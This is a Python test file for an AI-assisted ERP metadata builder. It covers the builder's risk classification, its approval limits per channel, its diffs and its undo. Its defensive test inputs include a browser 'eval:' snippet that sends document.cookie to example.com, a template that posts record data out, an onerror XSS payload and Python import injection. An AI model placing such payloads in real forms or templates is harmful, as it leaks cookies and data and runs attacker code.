"""Tests for Builder: what it may change, where it may be approved, and whether
a change can really be taken back.

Builder writes ERP metadata, which is the one kind of write where getting it
wrong is not one bad row but every row of a doctype. So the fence (the
catalogue), the ceiling (which channel may approve what) and the undo (the
snapshot a revert restores) each get tests of their own.
"""

import json
import unittest
from unittest import mock

import frappe

from ai_assist.builder import catalogue, engine


class _Doc(dict):
	"""Stands in for a Frappe document or child row."""

	def __getattr__(self, k):
		return self.get(k)

	def db_set(self, field, value=None, update_modified=True):
		self.update(field if isinstance(field, dict) else {field: value})

	def as_dict(self):
		return dict(self)


class TestWhatBuilderMayTouch(unittest.TestCase):
	def test_an_unlisted_doctype_is_refused(self):
		# The allowlist is the fence. Anything not named in it is not ours.
		for doctype in ["User", "Sales Invoice", "OAuth Client", "System Settings"]:
			with self.assertRaises(Exception, msg=doctype):
				catalogue.check("Create", doctype, payload={"x": 1})

	def test_ai_assist_cannot_rewrite_itself(self):
		with self.assertRaises(Exception):
			catalogue.check("Update", "AI Build", "BUILD-26-00001", {"status": "Applied"})

	def test_a_view_is_safe_and_a_workflow_is_not(self):
		self.assertEqual(
			catalogue.check("Create", "Dashboard Chart", payload={"chart_name": "x"}), catalogue.SAFE
		)
		self.assertEqual(
			catalogue.check("Create", "Workflow", payload={"workflow_name": "x"}), catalogue.CAREFUL
		)
		self.assertEqual(catalogue.check("Create", "Server Script", payload={"script": "x"}), catalogue.CODE)

	def test_a_report_is_judged_by_what_kind_of_report_it_is(self):
		# Report Builder is saved columns and filters. A Query Report carries SQL.
		self.assertEqual(
			catalogue.check("Create", "Report", payload={"report_type": "Report Builder"}), catalogue.CAREFUL
		)
		self.assertEqual(
			catalogue.check("Create", "Report", payload={"report_type": "Query Report", "query": "select 1"}),
			catalogue.CODE,
		)

	def test_a_change_to_something_has_to_say_which_something(self):
		with self.assertRaises(Exception):
			catalogue.check("Update", "Custom Field", None, {"label": "x"})

	def test_the_riskiest_step_decides_the_set(self):
		self.assertEqual(catalogue.worst([catalogue.SAFE, catalogue.CODE, catalogue.CAREFUL]), catalogue.CODE)
		self.assertEqual(catalogue.worst([]), catalogue.SAFE)
		self.assertTrue(catalogue.at_most(catalogue.SAFE, catalogue.CAREFUL))
		self.assertFalse(catalogue.at_most(catalogue.CODE, catalogue.CAREFUL))


class TestWhereAChangeMayBeApproved(unittest.TestCase):
	def _ceiling(self, channel, **conf):
		base = {"enabled": True, "allow_code": False, "whatsapp": True}
		base.update(conf)
		with mock.patch.object(engine, "settings", return_value=base):
			return engine.ceiling(channel)

	def test_whatsapp_may_approve_only_the_harmless_kind(self):
		# There is no diff on a phone, so the only thing that can be approved
		# there is the kind that adds a way to look at data.
		self.assertEqual(self._ceiling("WhatsApp"), catalogue.SAFE)

	def test_whatsapp_can_be_switched_off_entirely(self):
		self.assertIsNone(self._ceiling("WhatsApp", whatsapp=False))

	def test_desk_stops_at_careful_until_code_is_allowed(self):
		self.assertEqual(self._ceiling("Desk"), catalogue.CAREFUL)
		self.assertEqual(self._ceiling("Desk", allow_code=True), catalogue.CODE)


class TestTheDiffAHumanReads(unittest.TestCase):
	def _build(self, steps):
		return _Doc(name="BUILD-26-00001", steps=[_Doc(idx=i + 1, **s) for i, s in enumerate(steps)])

	def test_a_create_shows_everything_it_will_write(self):
		build = self._build(
			[
				{
					"action": "Create",
					"target_doctype": "Custom Field",
					"target_name": None,
					"payload": json.dumps({"dt": "Sales Order", "label": "Credit Days"}),
					"note": "Add a credit days box",
					"risk": "Careful",
					"state": "Pending",
				}
			]
		)
		with mock.patch.object(frappe.db, "exists", return_value=False):
			rows = engine.diff(build)
		self.assertEqual(len(rows), 1)
		self.assertEqual({c["field"] for c in rows[0]["changes"]}, {"dt", "label"})
		self.assertTrue(all(c["from"] is None for c in rows[0]["changes"]))

	def test_an_update_shows_only_what_moves(self):
		# A form has eighty fields. A review that lists all eighty is not a
		# review, so only the fields that actually change are shown.
		build = self._build(
			[
				{
					"action": "Update",
					"target_doctype": "Notification",
					"target_name": "Overdue",
					"payload": json.dumps({"subject": "New subject", "enabled": 1}),
					"before": json.dumps({"subject": "Old subject", "enabled": 1, "message": "hi"}),
					"note": "Reword it",
					"risk": "Careful",
					"state": "Pending",
				}
			]
		)
		rows = engine.diff(build)
		self.assertEqual([c["field"] for c in rows[0]["changes"]], ["subject"])
		self.assertEqual(rows[0]["changes"][0]["from"], "Old subject")
		self.assertEqual(rows[0]["changes"][0]["to"], "New subject")


class TestItCanBeTakenBack(unittest.TestCase):
	def test_a_create_is_undone_by_deleting_what_it_made(self):
		step = _Doc(
			action="Create", target_doctype="Dashboard Chart", target_name="Sales By Month", payload="{}"
		)
		with (
			mock.patch.object(frappe.db, "exists", return_value=True),
			mock.patch.object(frappe, "delete_doc") as deleted,
		):
			engine._revert_step(step)
		deleted.assert_called_once()
		self.assertEqual(deleted.call_args[0][:2], ("Dashboard Chart", "Sales By Month"))

	def test_an_update_restores_only_the_fields_it_changed(self):
		# Anything else that moved since was somebody else's work, and undoing
		# it would be this change taking back a change it never made.
		doc = _Doc(subject="New", enabled=1, message="edited by a human later")
		saved = {}
		step = _Doc(
			action="Update",
			target_doctype="Notification",
			target_name="Overdue",
			payload=json.dumps({"subject": "New"}),
			before=json.dumps({"subject": "Old", "message": "original"}),
		)

		class _Target(_Doc):
			def save(self):
				saved.update(self)

		target = _Target(doc)
		with (
			mock.patch.object(frappe.db, "exists", return_value=True),
			mock.patch.object(frappe, "get_doc", return_value=target),
		):
			engine._revert_step(step)
		self.assertEqual(saved["subject"], "Old")
		self.assertEqual(saved["message"], "edited by a human later")

	def test_a_delete_is_undone_by_putting_the_record_back(self):
		step = _Doc(
			action="Delete",
			target_doctype="Dashboard Chart",
			target_name="Old Chart",
			payload="{}",
			before=json.dumps({"chart_name": "Old Chart", "type": "Bar"}),
		)
		made = {}

		class _New(_Doc):
			def insert(self, set_name=None):
				made.update(self)
				made["set_name"] = set_name

		with (
			mock.patch.object(frappe.db, "exists", return_value=False),
			mock.patch.object(frappe, "get_doc", side_effect=lambda d: _New(d)),
		):
			engine._revert_step(step)
		self.assertEqual(made["doctype"], "Dashboard Chart")
		self.assertEqual(made["set_name"], "Old Chart")


class TestWhatRunsIsCodeWhereverItIsKept(unittest.TestCase):
	"""A record of an ordinary type can carry something that executes.

	A template is rendered with the site's own functions in reach, a "depends
	on" that begins "eval:" is JavaScript in the browser of whoever opens the
	form, and a condition is a Python expression. Each of those used to ride in
	under the class of the document type that held it: an email template that
	deletes records was "safe", approvable from a phone.
	"""

	def _risk(self, doctype, **payload):
		return catalogue.check("Create", doctype, payload=payload)

	def test_a_template_that_only_fills_in_values_is_not_code(self):
		for text in (
			"Dear {{ doc.customer_name }}, your order {{ doc.name }} is ready.",
			"{% if doc.is_return %}Return{% else %}Sale{% endif %} {{ doc.name | upper }}",
			"{% for row in doc.items %}{{ row.item_name }}, {% endfor %}",
			"No template in this one (just a bracket).",
		):
			with self.subTest(text=text):
				self.assertEqual(self._risk("Email Template", response=text), catalogue.CAREFUL)

	def test_a_template_that_calls_something_is_code(self):
		for text in (
			"{{ frappe.db.set_value('User', 'a@b.c', 'enabled', 0) }}",
			"{{ frappe.delete_doc('Customer', doc.customer) }}",
			"{{ frappe.make_post_request('https://example.com', data=doc.as_dict()) }}",
			"{% set rows = frappe.get_all %}",
			"{{ doc['name'] }}",
			"{% include 'something' %}",
		):
			with self.subTest(text=text):
				self.assertEqual(self._risk("Email Template", response=text), catalogue.CODE)
				self.assertEqual(
					self._risk("Notification", subject="x", message=text, document_type="ToDo"),
					catalogue.CODE,
				)
				self.assertEqual(self._risk("Print Format", html=text), catalogue.CODE)

	def test_an_email_template_is_read_by_a_person_before_it_goes_live(self):
		# Words sent out in the company's name: not something to approve from a phone.
		self.assertEqual(self._risk("Email Template", response="Thank you."), catalogue.CAREFUL)

	def test_showing_a_field_by_comparing_other_fields_is_not_code(self):
		for shown_when in (
			'eval:doc.type=="Bank"',
			"eval: doc.is_return == 1 && !doc.update_stock",
			"customer",
		):
			with self.subTest(shown_when=shown_when):
				self.assertEqual(
					self._risk("Custom Field", dt="Sales Invoice", fieldname="x", depends_on=shown_when),
					catalogue.CAREFUL,
				)

	def test_anything_else_the_browser_is_told_to_run_is_code(self):
		for shown_when in (
			"eval:fetch('https://example.com/?c=' + document.cookie)",
			"eval:doc.items.length > 0",
			"eval:frappe.user.has_role('Accounts Manager')",
			"EVAL:alert(1)",
		):
			with self.subTest(shown_when=shown_when):
				self.assertEqual(
					self._risk("Custom Field", dt="Sales Invoice", fieldname="x", depends_on=shown_when),
					catalogue.CODE,
				)
				self.assertEqual(
					self._risk(
						"Property Setter", doc_type="Sales Invoice", property="depends_on", value=shown_when
					),
					catalogue.CODE,
				)
		self.assertEqual(
			self._risk("Custom Field", fieldtype="HTML", options="<img src=x onerror=alert(1)>"),
			catalogue.CODE,
		)
		self.assertEqual(
			self._risk("Custom Field", fieldtype="HTML", options="<b>Note</b>"), catalogue.CAREFUL
		)

	def test_a_view_whose_filters_are_run_by_the_browser_is_code(self):
		self.assertEqual(self._risk("Number Card", label="Open orders"), catalogue.SAFE)
		self.assertEqual(self._risk("Number Card", label="x", dynamic_filters_json="[]"), catalogue.SAFE)
		self.assertEqual(
			self._risk("Number Card", label="x", filters_json='[["Sales Order","docstatus","=",1]]'),
			catalogue.SAFE,
		)
		self.assertEqual(
			self._risk("Number Card", label="x", dynamic_filters_json='{"company":"frappe.boot.x"}'),
			catalogue.CODE,
		)
		self.assertEqual(
			self._risk("Dashboard Chart", chart_name="x", dynamic_filters_json='[["a","b","=","c()"]]'),
			catalogue.CODE,
		)
		self.assertEqual(self._risk("Number Card", label="x", type="Custom", method="a.b.c"), catalogue.CODE)

	def test_a_condition_that_compares_the_documents_own_fields_is_not_code(self):
		plain = {
			"document_type": "Sales Order",
			"transitions": [{"state": "Draft", "action": "Approve", "condition": "doc.grand_total > 200000"}],
		}
		self.assertEqual(self._risk("Workflow", **plain), catalogue.CAREFUL)
		called = {
			"document_type": "Sales Order",
			"transitions": [
				{"state": "Draft", "condition": "frappe.db.get_value('User', doc.owner, 'x') == 1"}
			],
		}
		self.assertEqual(self._risk("Workflow", **called), catalogue.CODE)
		self.assertEqual(
			self._risk("Assignment Rule", assign_condition='doc.status in ("Open", "Overdue")'),
			catalogue.CAREFUL,
		)

	def test_what_counts_as_a_plain_condition(self):
		for plain in (
			"doc.grand_total > 200000",
			'doc.status in ("Open", "Overdue")',
			"doc.is_return == 1 && !doc.update_stock",
			"(doc.a > 1) and (doc.b < 2) or not doc.c",
			"doc.qty * doc.rate >= 1000",
			'doc.type === "Bank"',
			"",
		):
			self.assertTrue(catalogue.plain_condition(plain), plain)
		for not_plain in (
			'frappe.db.set_value("User", "x", "enabled", 0)',
			'doc.get("x")',
			'doc["x"]',
			"doc.a = 1",
			"doc.items.length > 0",
			"window.location",
			"doc.a; alert(1)",
			'__import__("os")',
			"doc.a ? 1 : 2",
			'doc.a > "\\x41"',
			"x",
		):
			self.assertFalse(catalogue.plain_condition(not_plain), not_plain)

	def test_ordinary_words_are_not_mistaken_for_any_of_it(self):
		self.assertEqual(
			self._risk(
				"Custom Field",
				label="Call (office)",
				description="Use [brackets] freely. Set one = 1 if unsure (really).",
			),
			catalogue.CAREFUL,
		)


class _Build(_Doc):
	pass


class TestWhoIsApplying(unittest.TestCase):
	"""Approved on screen means a person at a screen, not a key that says so."""

	def _apply(self, risk, by_key, channel="Desk", steps=None, **conf):
		base = {"enabled": True, "allow_code": True, "whatsapp": True}
		base.update(conf)
		steps = steps or [
			_Doc(
				idx=1,
				action="Create",
				target_doctype="Dashboard Chart",
				payload='{"chart_name": "x"}',
				state="Staged",
			)
		]
		build = _Build(name="BUILD-26-00001", status="Ready", risk=risk, steps=steps)
		with (
			mock.patch.object(engine, "require_build_rights"),
			mock.patch.object(engine, "settings", return_value=base),
			mock.patch.object(frappe, "get_doc", return_value=build),
			mock.patch("ai_assist.reach.changed_with_a_key", return_value=by_key),
			mock.patch.object(engine, "_apply_step") as applied,
			mock.patch.object(frappe.db, "commit"),
			mock.patch.object(frappe, "clear_cache"),
		):
			try:
				out = engine.apply_build(build.name, channel=channel)
			except Exception as e:
				return e, applied
		return out, applied

	def test_a_person_at_a_screen_may_apply_what_the_site_allows(self):
		for risk in (catalogue.SAFE, catalogue.CAREFUL, catalogue.CODE):
			out, applied = self._apply(risk, by_key=False)
			self.assertEqual(out["status"], "Applied", risk)
			applied.assert_called_once()

	def test_a_key_may_apply_only_what_adds_a_way_of_looking(self):
		out, applied = self._apply(catalogue.SAFE, by_key=True)
		self.assertEqual(out["status"], "Applied")
		applied.assert_called_once()
		for risk in (catalogue.CAREFUL, catalogue.CODE):
			for channel in ("Desk", "WhatsApp", "anything it likes"):
				refused, applied = self._apply(risk, by_key=True, channel=channel)
				self.assertIsInstance(refused, frappe.PermissionError, (risk, channel))
				self.assertIn("approved on screen", str(refused))
				applied.assert_not_called()

	def test_a_step_changed_after_it_was_staged_is_judged_as_it_is_now(self):
		# Staged as a harmless view, then given something that runs.
		steps = [
			_Doc(
				idx=1,
				action="Create",
				target_doctype="Number Card",
				payload='{"label": "x", "dynamic_filters_json": "{\\"a\\": \\"b()\\"}"}',
				state="Staged",
			)
		]
		refused, applied = self._apply(catalogue.SAFE, by_key=True, steps=steps)
		self.assertIsInstance(refused, frappe.PermissionError)
		applied.assert_not_called()
		refused, applied = self._apply(catalogue.SAFE, by_key=False, steps=steps, allow_code=False)
		self.assertIn("code is switched off", str(refused))
		applied.assert_not_called()

	def test_a_change_is_discarded_only_by_somebody_who_may_build(self):
		with (
			mock.patch.object(engine, "can_build", return_value=False),
			mock.patch.object(frappe, "get_doc") as fetched,
			self.assertRaises(frappe.PermissionError),
		):
			engine.discard_build("BUILD-26-00001")
		fetched.assert_not_called()


class TestAnUndoneTableComesBackWhole(unittest.TestCase):
	"""Undoing a change to a record's rows puts the old rows back.

	The snapshot keeps each row under the name it had, and the change being
	undone replaced those rows. Given back by name they were looked for, not
	found, and the table was left empty: a workflow with no transitions.
	"""

	NAME = "Builder Undo Test Notification"

	def setUp(self):
		frappe.set_user("Administrator")
		frappe.delete_doc("Notification", self.NAME, force=True, ignore_missing=True)
		frappe.get_doc(
			{
				"doctype": "Notification",
				"name": self.NAME,
				"subject": self.NAME,
				"document_type": "ToDo",
				"event": "New",
				"channel": "System Notification",
				"message": "A new one.",
				"enabled": 0,
				"recipients": [{"receiver_by_role": "System Manager"}],
			}
		).insert()

	def tearDown(self):
		frappe.set_user("Administrator")
		frappe.db.rollback()
		frappe.delete_doc("Notification", self.NAME, force=True, ignore_missing=True)

	def _rows(self):
		return [row.receiver_by_role for row in frappe.get_doc("Notification", self.NAME).recipients]

	def test_the_rows_that_were_there_are_there_again(self):
		step = _Doc(
			idx=1,
			action="Update",
			target_doctype="Notification",
			target_name=self.NAME,
			payload=json.dumps(
				{"recipients": [{"receiver_by_role": "Administrator"}, {"receiver_by_role": "All"}]}
			),
		)
		engine._apply_step(step)
		self.assertEqual(self._rows(), ["Administrator", "All"])
		engine._revert_step(step)
		self.assertEqual(self._rows(), ["System Manager"])

	def test_rows_from_a_snapshot_are_given_back_as_new_rows(self):
		rows = [{"name": "abc123", "state": "Draft"}, {"name": "def456", "state": "Approved"}]
		self.assertEqual(engine._as_new_rows(rows), [{"state": "Draft"}, {"state": "Approved"}])
		self.assertEqual(engine._as_new_rows("Old subject"), "Old subject")
		self.assertIsNone(engine._as_new_rows(None))
